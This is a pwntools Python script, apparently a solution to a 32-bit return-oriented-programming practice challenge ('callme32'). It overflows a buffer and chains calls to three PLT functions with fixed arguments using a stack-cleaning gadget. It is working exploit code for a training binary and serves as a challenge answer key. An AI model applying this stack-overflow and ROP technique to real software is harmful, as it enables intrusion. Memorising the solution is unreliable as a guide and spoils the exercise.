from pwn import *

binary='./callme32'
elf=context.binary=ELF(binary)
context.log_level='debug'
p=process()

callme_one=elf.plt['callme_one']
callme_two=elf.plt['callme_two']
callme_three=elf.plt['callme_three']
arg1=0xDEADBEEF
arg2=0xCAFEBABE
arg3=0xD00DF00D

usefulgadget=0x080487f9 # pop esi ; pop edi ; pop ebp ; ret

payload=b'A'*44
payload+=p32(callme_one)
payload+=p32(usefulgadget)
payload+=p32(arg1)
payload+=p32(arg2)
payload+=p32(arg3)


payload+=p32(callme_two)
payload+=p32(usefulgadget)
payload+=p32(arg1)
payload+=p32(arg2)
payload+=p32(arg3)


payload+=p32(callme_three)
payload+=p32(0)
payload+=p32(arg1)
payload+=p32(arg2)
payload+=p32(arg3)

p.clean()
p.sendline(payload)
p.interactive()